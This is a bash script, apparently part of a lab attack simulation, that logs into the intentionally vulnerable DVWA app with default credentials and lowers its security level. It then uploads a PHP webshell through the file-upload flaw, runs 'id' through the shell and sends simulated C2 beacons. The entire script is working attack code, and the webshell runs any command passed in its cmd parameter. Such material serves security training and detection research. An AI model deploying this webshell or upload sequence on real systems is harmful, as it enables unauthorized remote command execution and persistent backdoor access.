#!/bin/bash
# 1. Backdoor Attack - PHP webshell upload via DVWA File Upload vulnerability
set -e

TARGET="172.30.0.20"
ATTACKER="172.30.0.5"
LOG_FILE="/tmp/attack_logs/backdoor.log"

echo "[$(date '+%Y-%m-%d %H:%M:%S')] START backdoor attack" | tee -a "$LOG_FILE"

# Create a simple PHP webshell (no msfvenom dependency)
PAYLOAD_FILE="/tmp/backdoor_webshell.php"
cat > "$PAYLOAD_FILE" << 'PHPEOF'
<?php
// Simple webshell for C2 simulation
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    system($_REQUEST['cmd']);
    echo "</pre>";
}
if(isset($_REQUEST['beacon'])){
    echo "C2_BEACON_OK:".php_uname();
}
?>
PHPEOF

echo "[$(date '+%Y-%m-%d %H:%M:%S')] PHP webshell created: $(wc -c < $PAYLOAD_FILE) bytes" | tee -a "$LOG_FILE"

# Login to DVWA
COOKIE_JAR="/tmp/dvwa_cookies_bd.txt"
curl -s -c "$COOKIE_JAR" -L "http://$TARGET/login.php" > /dev/null
TOKEN=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "http://$TARGET/login.php" | grep -oP "user_token.*?value=\x27\K[^\x27]+" | head -1)

curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
  -d "username=admin&password=password&Login=Login&user_token=$TOKEN" \
  "http://$TARGET/login.php" > /dev/null

# Set security to low
curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
  -d "security=low&seclev_submit=Submit&user_token=$TOKEN" \
  "http://$TARGET/security.php" > /dev/null

# Upload webshell via File Upload vulnerability
UPLOAD_PAGE=$(curl -s -b "$COOKIE_JAR" "http://$TARGET/vulnerabilities/upload/")
UPLOAD_TOKEN=$(echo "$UPLOAD_PAGE" | grep -oP 'user_token.*?value="\K[^"]+' | head -1)

curl -s -b "$COOKIE_JAR" \
  -F "MAX_FILE_SIZE=100000" \
  -F "uploaded=@$PAYLOAD_FILE;filename=webshell.php;type=application/x-php" \
  -F "Upload=Upload" \
  -F "user_token=$UPLOAD_TOKEN" \
  "http://$TARGET/vulnerabilities/upload/" 2>&1 | tee -a "$LOG_FILE"

# Verify upload by executing the webshell
VERIFY=$(curl -s "http://$TARGET/hackable/uploads/webshell.php?cmd=id" | head -5)
echo "[$(date '+%Y-%m-%d %H:%M:%S')] Upload verification:" | tee -a "$LOG_FILE"
echo "$VERIFY" | tee -a "$LOG_FILE"

# C2 beacon simulation: send multiple commands
echo "[$(date '+%Y-%m-%d %H:%M:%S')] Starting C2 beaconing..." | tee -a "$LOG_FILE"
for i in $(seq 1 5); do
    RESP=$(curl -s "http://$TARGET/hackable/uploads/webshell.php?beacon=$i" | head -1)
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] Beacon #$i: $RESP" | tee -a "$LOG_FILE"
    sleep 1
done

echo "[$(date '+%Y-%m-%d %H:%M:%S')] END backdoor attack" | tee -a "$LOG_FILE"
